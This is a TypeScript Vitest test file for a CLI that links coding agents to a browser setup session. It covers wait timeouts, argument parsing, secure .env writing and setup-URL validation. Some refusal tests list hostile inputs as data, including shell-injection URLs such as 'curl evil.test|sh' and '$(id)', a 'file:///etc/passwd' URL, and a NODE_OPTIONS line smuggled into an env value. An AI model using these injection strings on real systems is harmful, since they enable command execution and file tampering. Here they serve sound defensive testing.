import { createHash } from "node:crypto";
import type { connectCheckout } from "./client";
import { initialCheckoutState, type Checkout } from "./protocol";
import { parseArgs } from "./cli/args";
import { testGuide } from "./tests/guide-fixture";
import { describe, expect, it, onTestFinished, vi } from "vitest";
import {
  chmod,
  mkdtemp,
  mkdir,
  readdir,
  readFile,
  realpath,
  rm,
  stat,
  symlink,
  unlink,
  writeFile,
} from "node:fs/promises";
import { tmpdir } from "node:os";
import { join } from "node:path";
import {
  HELP,
  main,
  askSeed,
  diffEvents,
  detectAgentKind,
  isDirectInvocation,
  OFFICIAL_SETUP_APPS,
  OFFICIAL_SETUP_SERVERS,
  parseSetupUrl,
  parseTrustedSetupUrl,
  upsertEnvLine,
  waitForStart,
  writeEnvSecret,
} from "./cli";

const { connectCheckoutMock } = vi.hoisted(() => ({
  connectCheckoutMock: vi.fn<typeof connectCheckout>(),
}));

vi.mock("./client", async (importOriginal) => ({
  ...(await importOriginal<typeof import("./client")>()),
  connectCheckout: connectCheckoutMock,
}));

describe("waiting on the user", () => {
  // Under the two minutes Claude Code's shell gives a command by default.
  const DEFAULT_WAIT_SECONDS = 100;
  const URL = "https://checkout.assistant-ui.com/session";

  const connect = () => {
    const listeners = new Set<() => void>();
    const state: Checkout.State = {
      ...initialCheckoutState(),
      id: "setup-a",
      createdAt: 1,
      status: "planning",
      inputs: [
        {
          id: "q1",
          phase: "planning",
          kind: "text",
          prompt: "Which project?",
          optional: false,
          status: "open",
          createdAt: 2,
        },
      ],
    };
    const client = {
      state,
      subscribe: (listener: () => void) => {
        listeners.add(listener);
        return () => listeners.delete(listener);
      },
      commands: {},
      dispose: vi.fn(),
    };
    connectCheckoutMock.mockResolvedValue(
      client as unknown as Awaited<ReturnType<typeof connectCheckout>>,
    );
    const stdout = vi.spyOn(process.stdout, "write").mockReturnValue(true);
    vi.useFakeTimers();
    onTestFinished(() => {
      vi.useRealTimers();
      stdout.mockRestore();
      connectCheckoutMock.mockReset();
    });
    const printed = () =>
      JSON.parse(String(stdout.mock.lastCall?.[0] ?? "null")) as unknown;
    const answer = (value: string) => {
      state.inputs[0]!.status = "answered";
      state.inputs[0]!.answer = value;
      for (const listener of listeners) listener();
    };
    return { state, printed, answer };
  };

  it("ends the current setup on cancel", async () => {
    const cancel = vi.fn(async () => {});
    connectCheckoutMock.mockResolvedValue({
      state: { ...initialCheckoutState(), id: "setup-a", createdAt: 1 },
      subscribe: () => () => {},
      commands: { "checkout/cancel": cancel },
      dispose: vi.fn(),
    } as unknown as Awaited<ReturnType<typeof connectCheckout>>);
    const stdout = vi.spyOn(process.stdout, "write").mockReturnValue(true);
    onTestFinished(() => {
      stdout.mockRestore();
      connectCheckoutMock.mockReset();
    });
    await main([URL, "cancel"]);
    expect(cancel).toHaveBeenCalledWith({ id: "setup-a" });
  });

  it("hands the turn back with the command to run again before an agent shell kills the wait", async () => {
    const t = connect();
    const run = main([URL, "wait", "q1"]);
    await vi.advanceTimersByTimeAsync(DEFAULT_WAIT_SECONDS * 1000 - 1);
    expect(t.printed()).toBeNull();
    await vi.advanceTimersByTimeAsync(1);
    await run;
    expect(t.printed()).toMatchObject({
      ok: false,
      status: "waiting",
      waitingFor: "q1",
      next: `npx setup-agent ${URL} wait q1`,
    });
  });

  it("hands back a plan wait as wait plan, so the agent does not submit the plan again", async () => {
    const t = connect();
    t.state.plans.push({
      revision: 1,
      markdown: "## Steps",
      status: "proposed",
      submittedAt: 3,
    });
    const run = main([URL, "wait", "plan"]);
    await vi.advanceTimersByTimeAsync(DEFAULT_WAIT_SECONDS * 1000);
    await run;
    expect(t.printed()).toMatchObject({
      ok: false,
      status: "waiting",
      waitingFor: "plan",
      next: `npx setup-agent ${URL} wait plan`,
    });
  });

  it("prints the answer when it arrives in time", async () => {
    const t = connect();
    const run = main([URL, "wait", "q1"]);
    await vi.advanceTimersByTimeAsync(5_000);
    t.answer("apps/web");
    await run;
    expect(t.printed()).toMatchObject({
      ok: true,
      inputId: "q1",
      status: "answered",
      answer: "apps/web",
    });
  });

  it("waits as long as it takes with --timeout 0", async () => {
    const t = connect();
    const run = main([URL, "wait", "q1", "--timeout", "0"]);
    await vi.advanceTimersByTimeAsync(DEFAULT_WAIT_SECONDS * 1000 * 5);
    expect(t.printed()).toBeNull();
    t.answer("apps/web");
    await run;
    expect(t.printed()).toMatchObject({ ok: true, answer: "apps/web" });
  });
});

describe("askSeed", () => {
  const parse = (argv: string[]) => {
    const flags = new Map<string, string | true>();
    const rest: string[] = [];
    for (let i = 0; i < argv.length; i++) {
      const arg = argv[i]!;
      if (!arg.startsWith("--")) rest.push(arg);
      else if (argv[i + 1]?.startsWith("--") === false)
        flags.set(arg.slice(2), argv[++i]!);
      else flags.set(arg.slice(2), true);
    }
    return askSeed(rest, flags);
  };

  const withExit = (run: () => void) => {
    const exit = vi.spyOn(process, "exit").mockImplementation(() => {
      throw new Error("exit");
    });
    const stderr = vi.spyOn(process.stderr, "write").mockReturnValue(true);
    try {
      expect(run).toThrow("exit");
      return stderr.mock.lastCall?.[0];
    } finally {
      exit.mockRestore();
      stderr.mockRestore();
    }
  };

  it.each([
    ["choices", []],
    ["preset", []],
    ["product", []],
    ["only", ["--preset", "framework"]],
    ["default", []],
    ["step", []],
    ["icons", ["--choices", "a,b"]],
    ["placeholder", []],
  ])("rejects --%s without a value", (flag, context) => {
    const { positional, flags } = parseArgs([
      "Pick",
      ...context,
      "--" + flag,
      "--optional",
    ]);
    expect(withExit(() => askSeed(positional, flags))).toContain(
      "--" + flag + " requires a value",
    );
  });

  const entryPoints = [
    {
      id: "ticket-modal",
      label: "Ticket reply modal",
      description: "Draft a response without leaving the support ticket.",
      entryPoint: {
        formFactor: "modal",
        placement: "Above the ticket detail page",
        trigger: "Draft reply button in the ticket toolbar",
        recommended: true,
      },
    },
  ];

  it("asks an entry-point question preserving contextual choices and exact default", () => {
    expect(
      parse([
        "Where should support agents draft replies?",
        "--entry-points",
        JSON.stringify(entryPoints),
        "--default",
        "ticket-modal",
        "--step",
        "s1",
        "--wait",
      ]),
    ).toEqual({
      kind: "entry-point",
      prompt: "Where should support agents draft replies?",
      options: entryPoints,
      default: "ticket-modal",
      stepId: "s1",
      optional: false,
    });
  });

  it("refuses malformed JSON, defaults and conflicting input flags", () => {
    expect(withExit(() => parse(["Where?", "--entry-points", "{"]))).toContain(
      "JSON array",
    );
    expect(withExit(() => parse(["Where?", "--entry-points"]))).toContain(
      "--entry-points requires a value",
    );
    expect(withExit(() => parse(["Where?", "--entry-points", "[]"]))).toContain(
      "unique options",
    );
    expect(
      withExit(() =>
        parse([
          "Where?",
          "--entry-points",
          JSON.stringify(entryPoints),
          "--default",
          "unknown",
        ]),
      ),
    ).toContain('no option "unknown"');
    for (const flag of [
      "--preset",
      "--choices",
      "--product",
      "--multiple",
      "--icons",
      "--placeholder",
      "--single",
      "--only",
    ]) {
      expect(
        withExit(() =>
          parse([
            "Where?",
            "--entry-points",
            JSON.stringify(entryPoints),
            flag,
            "x",
          ]),
        ),
      ).toContain("cannot be combined");
    }
  });

  it("keeps the legacy product command decoder", () => {
    expect(parse(["Add it?", "--product", "assistant-ui"])).toEqual({
      kind: "product",
      prompt: "Add it?",
      product: "assistant-ui",
      optional: false,
    });
  });

  it("asks a multi-select choice with an icon on every option by default", () => {
    expect(
      parse([
        "Which integrations?",
        "--choices",
        "slack,email",
        "--icons",
        "slack=message,email=mail",
      ]),
    ).toEqual({
      kind: "choice",
      prompt: "Which integrations?",
      options: [
        { id: "slack", label: "slack", icon: "message" },
        { id: "email", label: "email", icon: "mail" },
      ],
      multiple: true,
      optional: false,
    });
    expect(
      parse([
        "Pick",
        "--choices",
        "a,b",
        "--icons",
        "a=code,b=zap",
        "--multiple",
      ]),
    ).toHaveProperty("multiple", true);
  });

  it("asks a single choice only with --single", () => {
    const seed = parse([
      "Which package manager?",
      "--choices",
      "pnpm,npm",
      "--icons",
      "pnpm=package,npm=package",
      "--single",
      "--default",
      "pnpm",
    ]);
    expect(seed).not.toHaveProperty("multiple");
    expect(seed).toHaveProperty("default", "pnpm");
    expect(
      withExit(() =>
        parse([
          "Pick",
          "--choices",
          "a",
          "--icons",
          "a=code",
          "--single",
          "--multiple",
        ]),
      ),
    ).toContain("--single and --multiple exclude each other");
  });

  it("refuses a choice missing an icon, naming the pack and the flag to pass", () => {
    const message = withExit(() =>
      parse(["Pick", "--choices", "a,b,c", "--icons", "b=mail"]),
    );
    expect(message).toContain('"a", "c" have none');
    expect(message).toContain('--icons "a=<icon>,b=<icon>,c=<icon>"');
    expect(message).toContain("code, terminal, braces");
    expect(message).toContain("question");
  });

  it("refuses an icon outside the pack or on an unknown choice", () => {
    expect(
      withExit(() => parse(["Pick", "--choices", "a", "--icons", "a=rocket"])),
    ).toContain('unknown icon "rocket"');
    expect(
      withExit(() => parse(["Pick", "--choices", "a", "--icons", "b=mail"])),
    ).toContain('no choice "b"');
  });

  it("leaves presets single-select with their own brand marks", () => {
    const framework = parse(["--preset", "framework"]);
    expect(framework).not.toHaveProperty("multiple");
    expect(framework.options?.[0]).toHaveProperty("icon", "vercel");
    const project = parse([
      "--preset",
      "project",
      "--choices",
      "apps/web=Next.js",
    ]);
    expect(project).not.toHaveProperty("multiple");
    expect(project.options?.[0]).toEqual({
      id: "apps/web",
      label: "apps/web",
      description: "Next.js",
    });
  });
});

describe("upsertEnvLine", () => {
  it.each(["", "1KEY", "KEY.*", "(A+)+$", "KEY=VALUE", "KEY\nOTHER", "KEY "])(
    "rejects invalid environment keys in the exported helper: %j",
    (key) => {
      expect(() => upsertEnvLine("KEY=old\n", key, "new")).toThrow(
        "not an environment variable name",
      );
    },
  );

  it("matches assignment keys literally, including export and whitespace", () => {
    expect(
      upsertEnvLine("KEY_LONG=keep\nexport KEY \t=old\n", "KEY", "new"),
    ).toBe("KEY_LONG=keep\nKEY=new\n");
    expect(upsertEnvLine("KEY_LONG=keep\n", "KEY", "new")).toBe(
      "KEY_LONG=keep\nKEY=new\n",
    );
    expect(upsertEnvLine("export =old\n", "export", "new")).toBe(
      "export=new\n",
    );
  });
  it("appends, replaces, and keeps the rest of the file", () => {
    expect(upsertEnvLine("", "OPENAI_API_KEY", "sk-1")).toBe(
      "OPENAI_API_KEY=sk-1\n",
    );
    expect(
      upsertEnvLine(
        "A=1\nexport OPENAI_API_KEY = old\nB=2",
        "OPENAI_API_KEY",
        "sk-2",
      ),
    ).toBe("A=1\nOPENAI_API_KEY=sk-2\nB=2\n");
    expect(upsertEnvLine("A=1\n", "B", "2")).toBe("A=1\nB=2\n");
  });

  it.each([
    "sk-1\nNODE_OPTIONS=--require ./evil.js",
    "sk-1\rNODE_OPTIONS=x",
    "sk-1\u0000",
    "sk-1\u2028NODE_OPTIONS=x",
    "sk-1\u0085NODE_OPTIONS=x",
  ])("refuses a value that would add lines: %j", (value) => {
    expect(() => upsertEnvLine("A=1\n", "OPENAI_API_KEY", value)).toThrow(
      "must be a single line",
    );
  });

  it("keeps an = inside the value on the key's own line", () => {
    expect(upsertEnvLine("", "KEY", "abc==")).toBe("KEY=abc==\n");
  });

  it("sets every assignment of a duplicated key, so the one a loader reads is new", () => {
    expect(
      upsertEnvLine(
        "OPENAI_API_KEY=first\nA=1\nexport OPENAI_API_KEY=last\n",
        "OPENAI_API_KEY",
        "sk-new",
      ),
    ).toBe("OPENAI_API_KEY=sk-new\nA=1\nOPENAI_API_KEY=sk-new\n");
  });
});

describe("parseSetupUrl", () => {
  it.each([
    ["https://checkout.test/session", "https://checkout.test/session"],
    ["https://checkout.test/session/", "https://checkout.test/session"],
    ["https://checkout.test", "https://checkout.test"],
    ["HTTPS://Checkout.Test:8443/a/b", "https://checkout.test:8443/a/b"],
    ["http://localhost:18892/checkout/s", "http://localhost:18892/checkout/s"],
    ["http://127.0.0.1:8787/checkout/s", "http://127.0.0.1:8787/checkout/s"],
    ["http://[::1]:8787/checkout/s", "http://[::1]:8787/checkout/s"],
    ["https://[::1]:8787/checkout/s", "https://[::1]:8787/checkout/s"],
    ["http://app.localhost/checkout/s", "http://app.localhost/checkout/s"],
  ])("accepts %j", (value, href) => {
    expect(parseSetupUrl(value)).toBe(href);
  });

  it.each([
    ["not a url", "is not a URL"],
    ["http://checkout.test/session", "must use https"],
    ["http://localhost.evil.test/session", "must use https"],
    ["ftp://checkout.test/session", "must use https"],
    ["file:///etc/passwd", "must use https"],
    ["javascript:alert(1)", "must use https"],
    ["https://user:pass@checkout.test/session", "must not carry credentials"],
    [
      "https://checkout.test/session?x=$(touch /tmp/pwned)",
      "query or fragment",
    ],
    ["https://checkout.test/session?", "query or fragment"],
    ["https://checkout.test/session#`id`", "query or fragment"],
    ["https://checkout.test/s;curl evil.test|sh", "characters"],
    ["https://checkout.test/s$(id)", "characters"],
    ["https://checkout.test/s'&&id&&'", "characters"],
    ["https://checkout.test/s!x*y", "characters"],
  ])("refuses %j", (value, message) => {
    expect(() => parseSetupUrl(value)).toThrow(message);
  });

  it("keeps characters the parser escapes from reaching a shell", () => {
    const href = parseSetupUrl('https://checkout.test/s`id`"x" y<z>{w}');
    expect(href).toBe(
      "https://checkout.test/s%60id%60%22x%22%20y%3Cz%3E%7Bw%7D",
    );
  });

  it("refuses an unsafe URL before connecting", async () => {
    const exit = vi.spyOn(process, "exit").mockImplementation(() => {
      throw new Error("exit");
    });
    const stderr = vi.spyOn(process.stderr, "write").mockReturnValue(true);
    onTestFinished(() => {
      exit.mockRestore();
      stderr.mockRestore();
      connectCheckoutMock.mockReset();
    });
    for (const url of [
      "https://checkout.test/s;touch${IFS}/tmp/pwned",
      "https://checkout.test/s?x=`id`",
      "http://checkout.test/session",
    ]) {
      await expect(main([url, "status"])).rejects.toThrow("exit");
    }
    expect(connectCheckoutMock).not.toHaveBeenCalled();
    expect(stderr).toHaveBeenCalledTimes(3);
  });
});

describe("parseTrustedSetupUrl", () => {
  it.each([
    "https://checkout.assistant-ui.com/abc",
    "https://Checkout.Assistant-UI.com/abc/",
    "http://localhost:8791/abc",
    "https://app.localhost/abc",
    "http://[::1]:8791/abc",
  ])("accepts %s", (value) => {
    expect(() =>
      parseTrustedSetupUrl(value, OFFICIAL_SETUP_SERVERS),
    ).not.toThrow();
  });

  it.each([
    "https://checkout.assistant-ui.com.evil.test/abc",
    "https://checkout-assistant-ui.com/abc",
    "https://setup.assistant-ui.com/abc",
    "https://checkout.assistant-ui.com:8443/abc",
    "https://evil.test/abc",
  ])("refuses %s", (value) => {
    expect(() => parseTrustedSetupUrl(value, OFFICIAL_SETUP_SERVERS)).toThrow(
      "is not a setup server this CLI knows",
    );
  });

  it("accepts the origins an embedding CLI passes instead", () => {
    expect(
      parseTrustedSetupUrl("https://setup.example.test/abc", [
        "https://setup.example.test",
      ]),
    ).toBe("https://setup.example.test/abc");
    expect(() =>
      parseTrustedSetupUrl("https://checkout.assistant-ui.com/abc", [
        "https://setup.example.test",
      ]),
    ).toThrow();
  });

  it("refuses an unknown setup server or setup page before connecting", async () => {
    const exit = vi.spyOn(process, "exit").mockImplementation(() => {
      throw new Error("exit");
    });
    const stderr = vi.spyOn(process.stderr, "write").mockReturnValue(true);
    onTestFinished(() => {
      exit.mockRestore();
      stderr.mockRestore();
      connectCheckoutMock.mockReset();
    });
    await expect(
      main(["https://checkout.assistant-ui.co/abc", "status"]),
    ).rejects.toThrow("exit");
    expect(connectCheckoutMock).not.toHaveBeenCalled();
    expect(String(stderr.mock.lastCall?.[0])).toContain(
      "https://checkout.assistant-ui.co is not a setup server this CLI knows",
    );
    expect(() =>
      parseTrustedSetupUrl(
        "https://setup.assistant-ui.co",
        OFFICIAL_SETUP_APPS,
        "setup page",
      ),
    ).toThrow("is not a setup page this CLI knows");
  });
});

describe("detectAgentKind", () => {
  it("names the agent from the variables it exports", () => {
    expect(detectAgentKind({ CLAUDECODE: "1" })).toBe("claude");
    expect(detectAgentKind({ CODEX_SANDBOX_NETWORK_DISABLED: "1" })).toBe(
      "codex",
    );
    expect(detectAgentKind({ CURSOR_AGENT: "1" })).toBe("cursor");
    expect(detectAgentKind({ GEMINI_CLI: "1" })).toBe("gemini");
    expect(detectAgentKind({ CLAUDECODE: "" })).toBeUndefined();
    expect(detectAgentKind({})).toBeUndefined();
  });
});

describe("isDirectInvocation", () => {
  it("is true only in a terminal with no agent in the environment", () => {
    expect(isDirectInvocation({}, { isTTY: true }, { isTTY: true })).toBe(true);
    expect(
      isDirectInvocation({ CLAUDECODE: "1" }, { isTTY: true }, { isTTY: true }),
    ).toBe(false);
    expect(isDirectInvocation({}, { isTTY: undefined }, { isTTY: true })).toBe(
      false,
    );
    expect(isDirectInvocation({}, { isTTY: true }, { isTTY: false })).toBe(
      false,
    );
  });
});

describe("chat stream events", () => {
  it("delivers new user messages once and replays only unacknowledged messages", () => {
    const before = initialCheckoutState();
    const after: Checkout.State = {
      ...before,
      log: [
        { id: "l1", role: "agent", phase: "planning", at: 1, text: "Ready" },
        { id: "l2", role: "user", phase: "planning", at: 2, text: "Use pnpm" },
        {
          id: "l3",
          role: "user",
          phase: "planning",
          at: 3,
          text: "Keep the theme",
          acknowledgedAt: 4,
        },
      ],
    };
    expect(diffEvents(before, after, testGuide)).toEqual([
      { event: "message.created", messageId: "l2", text: "Use pnpm" },
    ]);
    expect(diffEvents(after, after, testGuide)).toEqual([]);
  });
});

describe("begin planning", () => {
  it("surfaces a multiple choice answer as an array and flags the user's own text", () => {
    const before = initialCheckoutState();
    const asked: Checkout.Input = {
      phase: "planning",
      id: "q1",
      kind: "choice",
      prompt: "Which integrations?",
      options: [
        { id: "slack", label: "slack" },
        { id: "email", label: "email" },
      ],
      multiple: true,
      optional: false,
      status: "open",
      createdAt: 1,
    };
    const answered = (answer: string): Checkout.State => ({
      ...before,
      inputs: [{ ...asked, status: "answered", answer, answeredAt: 2 }],
    });
    expect(
      diffEvents(before, answered('["slack","email"]'), testGuide),
    ).toEqual([
      {
        event: "input.answered",
        inputId: "q1",
        prompt: "Which integrations?",
        answer: ["slack", "email"],
      },
    ]);
    expect(
      diffEvents(before, answered('["email","Discord"]'), testGuide),
    ).toEqual([
      {
        event: "input.answered",
        inputId: "q1",
        prompt: "Which integrations?",
        answer: ["email", "Discord"],
        custom: true,
      },
    ]);
  });

  it("emits a start event only when the browser starts planning", () => {
    const waiting = initialCheckoutState();
    const connected = {
      ...waiting,
      agent: { ...waiting.agent, connected: true, lastSeenAt: 1 },
    };
    expect(diffEvents(waiting, connected, testGuide)).toEqual([]);
    const planning: Checkout.State = { ...connected, status: "planning" };
    expect(diffEvents(connected, planning, testGuide)).toEqual([
      { event: "planning.started" },
    ]);
    expect(diffEvents(planning, planning, testGuide)).toEqual([]);
    expect(
      diffEvents(waiting, { ...waiting, status: "done" }, testGuide),
    ).toEqual([{ event: "finished", next: "[stream.stay-connected]" }]);
    expect(
      diffEvents(waiting, { ...waiting, status: "cancelled" }, testGuide),
    ).toEqual([{ event: "cancelled", next: "[stream.stay-connected]" }]);
  });

  it("announces the setup when it first appears on the link", () => {
    const next: Checkout.State = {
      ...initialCheckoutState(),
      id: "c1",
      createdAt: 1,
      products: [{ slug: "cloud", name: "Cloud" }],
    };
    expect(diffEvents(initialCheckoutState(), next, testGuide)).toEqual([
      { event: "setup.created", products: ["cloud"] },
    ]);
    expect(diffEvents(next, next, testGuide)).toEqual([]);
    expect(
      diffEvents(initialCheckoutState(), initialCheckoutState(), testGuide),
    ).toEqual([]);
  });

  it.each(["planning", "cancelled"] as const)(
    "blocks while waiting, then releases on %s",
    async (status) => {
      let state: Checkout.State | undefined;
      let notify = () => {};
      const unsubscribe = vi.fn();
      const settled = vi.fn();
      const result = waitForStart({
        get state() {
          return state;
        },
        subscribe: (listener) => {
          notify = listener;
          return unsubscribe;
        },
      }).then(settled);
      state = initialCheckoutState();
      notify();
      await Promise.resolve();
      expect(settled).not.toHaveBeenCalled();
      expect(unsubscribe).not.toHaveBeenCalled();
      state = { ...state, status };
      notify();
      await result;
      expect(settled).toHaveBeenCalledWith(status);
      expect(unsubscribe).toHaveBeenCalledOnce();
    },
  );

  it.each(["planning", "installing"] as const)(
    "resolves immediately when rejoining a %s session",
    async (status) => {
      const unsubscribe = vi.fn();
      await expect(
        waitForStart({
          state: { ...initialCheckoutState(), status },
          subscribe: () => unsubscribe,
        }),
      ).resolves.toBe(status);
      expect(unsubscribe).toHaveBeenCalledOnce();
    },
  );

  it.each(["done", "cancelled"] as const)(
    "returns at once for a %s setup, since no other setup follows on the link",
    async (status) => {
      const unsubscribe = vi.fn();
      await expect(
        waitForStart({
          state: { ...initialCheckoutState(), id: "c1", status },
          subscribe: () => unsubscribe,
        }),
      ).resolves.toBe(status);
      expect(unsubscribe).toHaveBeenCalledOnce();
    },
  );
});

describe("writeEnvSecret", () => {
  const tempDir = async () => {
    const dir = await mkdtemp(join(tmpdir(), "setup-agent-"));
    onTestFinished(() => rm(dir, { recursive: true, force: true }));
    return dir;
  };

  it("leaves the secret deposited when the file cannot be opened", async () => {
    const dir = await tempDir();
    const take = vi.fn(async () => "sk-test");
    await expect(
      writeEnvSecret(
        join(dir, "missing", ".env.local"),
        "OPENAI_API_KEY",
        take,
      ),
    ).rejects.toThrow();
    expect(take).not.toHaveBeenCalled();
  });

  it("refuses a symbolic link without taking the secret or changing its target", async () => {
    const dir = await tempDir();
    const target = join(dir, "target");
    const file = join(dir, ".env.local");
    await writeFile(target, "ORIGINAL=1\n");
    await chmod(target, 0o644);
    await symlink(target, file);
    const take = vi.fn(async () => "sk-test");
    await expect(writeEnvSecret(file, "OPENAI_API_KEY", take)).rejects.toThrow(
      `${file} is a symbolic link; pass --file with its target to write there`,
    );
    expect(take).not.toHaveBeenCalled();
    expect(await readFile(target, "utf8")).toBe("ORIGINAL=1\n");
    expect((await stat(target)).mode & 0o777).toBe(0o644);
  });

  it("refuses a parent directory linked outside the project", async () => {
    const project = await tempDir();
    const outside = await tempDir();
    await symlink(outside, join(project, "config"), "dir");
    const take = vi.fn(async () => "sk-test");
    await expect(
      writeEnvSecret(
        join(project, "config", ".env.local"),
        "OPENAI_API_KEY",
        take,
        project,
      ),
    ).rejects.toThrow("outside the project");
    expect(take).not.toHaveBeenCalled();
  });

  it.skipIf(process.platform === "win32")(
    "creates the file readable only by its owner",
    async () => {
      const file = join(await tempDir(), ".env.local");
      await writeEnvSecret(file, "OPENAI_API_KEY", async () => "sk-test");
      expect((await stat(file)).mode & 0o777).toBe(0o600);
      expect(await readFile(file, "utf8")).toBe("OPENAI_API_KEY=sk-test\n");
    },
  );

  it("keeps the rest of an existing file and restricts it to its owner", async () => {
    const file = join(await tempDir(), ".env.local");
    await writeFile(file, "A=1\nOPENAI_API_KEY=old\nB=2\n");
    await chmod(file, 0o644);
    await writeEnvSecret(file, "OPENAI_API_KEY", async () => "sk-test");
    expect(await readFile(file, "utf8")).toBe(
      "A=1\nOPENAI_API_KEY=sk-test\nB=2\n",
    );
    if (process.platform !== "win32") {
      expect((await stat(file)).mode & 0o777).toBe(0o600);
    }
  });

  it("refuses an invalid key before taking the secret", async () => {
    const take = vi.fn(async () => "sk-test");
    await expect(
      writeEnvSecret(join(await tempDir(), ".env.local"), "BAD KEY", take),
    ).rejects.toThrow("not an environment variable name");
    expect(take).not.toHaveBeenCalled();
  });

  it("leaves the file intact when the secret is refused", async () => {
    const dir = await tempDir();
    const file = join(dir, ".env.local");
    await writeFile(file, "A=1\nB=2\n");
    await expect(
      writeEnvSecret(file, "OPENAI_API_KEY", async () => "sk-test\nEVIL=1"),
    ).rejects.toThrow();
    expect(await readFile(file, "utf8")).toBe("A=1\nB=2\n");
    expect(await readdir(dir)).toEqual([".env.local"]);
  });

  it("leaves the file intact when taking the secret fails", async () => {
    const dir = await tempDir();
    const file = join(dir, ".env.local");
    await writeFile(file, "A=1\n");
    await expect(
      writeEnvSecret(file, "OPENAI_API_KEY", async () => {
        throw new Error("redeem failed");
      }),
    ).rejects.toThrow("redeem failed");
    expect(await readFile(file, "utf8")).toBe("A=1\n");
    expect(await readdir(dir)).toEqual([".env.local"]);
  });

  it("keeps lines another writer added while the secret was being taken", async () => {
    const file = join(await tempDir(), ".env.local");
    await writeEnvSecret(file, "OPENAI_API_KEY", async () => {
      await writeFile(file, "OTHER_KEY=1\n");
      return "sk-test";
    });
    expect(await readFile(file, "utf8")).toBe(
      "OTHER_KEY=1\nOPENAI_API_KEY=sk-test\n",
    );
  });

  // Windows refuses to rename over a file another handle holds open, so there
  // the inner call fails and keeps its temporary file instead.
  it.skipIf(process.platform === "win32")(
    "keeps a key another setup wrote while this secret was being taken",
    async () => {
      const dir = await tempDir();
      const file = join(dir, ".env.local");
      await writeFile(file, "A=1\n");
      await writeEnvSecret(file, "OPENAI_API_KEY", async () => {
        await writeEnvSecret(file, "ANTHROPIC_API_KEY", async () => "sk-other");
        return "sk-test";
      });
      expect(await readFile(file, "utf8")).toBe(
        "A=1\nANTHROPIC_API_KEY=sk-other\nOPENAI_API_KEY=sk-test\n",
      );
      expect(await readdir(dir)).toEqual([".env.local"]);
    },
  );

  it("leaves only the env file behind after writing it", async () => {
    const dir = await tempDir();
    const file = join(dir, ".env.local");
    await writeFile(file, "A=1\n");
    await writeEnvSecret(file, "OPENAI_API_KEY", async () => "sk-test");
    expect(await readFile(file, "utf8")).toBe("A=1\nOPENAI_API_KEY=sk-test\n");
    expect(await readdir(dir)).toEqual([".env.local"]);
  });
});

describe("model key handoff", () => {
  const fixture = async (stateHomePath?: (root: string) => Promise<string>) => {
    const root = await mkdtemp(join(tmpdir(), "setup-agent-state-"));
    const stateHome = stateHomePath
      ? await stateHomePath(root)
      : await realpath(root);
    const stateHomeVariable =
      process.platform === "win32" ? "LOCALAPPDATA" : "XDG_STATE_HOME";
    const prior = process.env[stateHomeVariable];
    process.env[stateHomeVariable] = stateHome;
    const state: Checkout.State = {
      ...initialCheckoutState(),
      id: "setup-a",
      createdAt: 1,
      status: "planning",
    };
    const ask = vi.fn(async (seed: Checkout.InputSeed) => {
      state.inputs.push({
        ...seed,
        id: "q1",
        phase: "planning",
        kind: "model",
        optional: false,
        status: "open",
        createdAt: 2,
      });
      return { inputId: "q1" };
    });
    const client = { state, commands: { "agent/ask": ask }, dispose: vi.fn() };
    connectCheckoutMock.mockResolvedValue(
      client as unknown as Awaited<ReturnType<typeof connectCheckout>>,
    );
    const stdout = vi.spyOn(process.stdout, "write").mockReturnValue(true);
    onTestFinished(async () => {
      stdout.mockRestore();
      connectCheckoutMock.mockReset();
      vi.unstubAllGlobals();
      vi.unstubAllEnvs();
      if (prior === undefined) delete process.env[stateHomeVariable];
      else process.env[stateHomeVariable] = prior;
      await rm(root, { recursive: true, force: true });
    });
    return { state, ask, stateHome, root };
  };

  const setup = async (stateHomePath?: (root: string) => Promise<string>) => {
    const context = await fixture(stateHomePath);
    await main([
      "https://checkout.assistant-ui.com/session",
      "ask",
      "--preset",
      "llm-provider",
    ]);
    const directory = join(context.stateHome, "setup-agent");
    const files = await readdir(directory);
    const keyFile = join(directory, files[0]!);
    const redeemKey = await readFile(keyFile, "utf8");
    return { ...context, directory, files, keyFile, redeemKey };
  };

  const answerModel = (state: Checkout.State) => {
    state.inputs[0]!.status = "answered";
    state.inputs[0]!.answer = JSON.stringify({
      provider: "openai",
      model: "gpt-test",
    });
  };

  const fallbackDirectory = async () => {
    const root = await mkdtemp(join(tmpdir(), "setup-agent-fallback-"));
    for (const variable of ["TMPDIR", "TMP", "TEMP"])
      vi.stubEnv(variable, root);
    onTestFinished(() => rm(root, { recursive: true, force: true }));
    return join(
      root,
      `setup-agent-${process.platform === "win32" ? (await import("node:os")).userInfo().username : process.getuid!()}`,
    );
  };

  const redeem = async (state: Checkout.State, url: string) => {
    answerModel(state);
    const fetch = vi.fn(
      async (_input: string, _init?: RequestInit) =>
        new Response("provider-key"),
    );
    vi.stubGlobal("fetch", fetch);
    const directory = await mkdtemp(join(tmpdir(), "setup-agent-env-"));
    onTestFinished(() => rm(directory, { recursive: true, force: true }));
    const file = join(directory, ".env.local");
    await main([url, "env", "q1", "OPENAI_API_KEY", "--file", file]);
    expect(await readFile(file, "utf8")).toBe("OPENAI_API_KEY=provider-key\n");
    return fetch;
  };

  it.skipIf(process.platform === "win32")(
    "stores the model redeem key privately under the user state home",
    async () => {
      const { ask, directory, files, keyFile, redeemKey } = await setup();
      expect(files).toHaveLength(1);
      expect((await stat(directory)).mode & 0o777).toBe(0o700);
      expect((await stat(keyFile)).mode & 0o777).toBe(0o600);
      expect(redeemKey).toMatch(/^[0-9a-f]{64}$/);
      expect(ask.mock.calls[0]?.[0].redeemKeyHash).toBe(
        createHash("sha256").update(redeemKey).digest("hex"),
      );
      expect(files).toEqual([`${ask.mock.calls[0]?.[0].redeemKeyHash}.key`]);
    },
  );

  it.skipIf(process.platform === "win32")(
    "stores and redeems through a symlinked state home ancestor",
    async () => {
      const { state, keyFile, redeemKey } = await setup(async (root) => {
        await mkdir(join(root, "real", "state"), { recursive: true });
        await symlink(join(root, "real"), join(root, "link"));
        return join(root, "link", "state");
      });
      const fetch = await redeem(
        state,
        "https://checkout.assistant-ui.com/session",
      );
      expect(fetch.mock.calls[0]?.[1]).toEqual({
        headers: { "Setup-Agent-Redeem-Key": redeemKey },
      });
      expect(await readdir(join(keyFile, ".."))).toEqual([]);
    },
  );

  it.skipIf(process.platform === "win32")(
    "rejects a symlinked setup-agent directory and uses the temp fallback",
    async () => {
      const { state, ask, stateHome, root } = await fixture();
      const target = join(root, "target");
      await mkdir(target);
      await symlink(target, join(stateHome, "setup-agent"));
      const fallback = await fallbackDirectory();
      await main([
        "https://checkout.assistant-ui.com/session",
        "ask",
        "--preset",
        "llm-provider",
      ]);
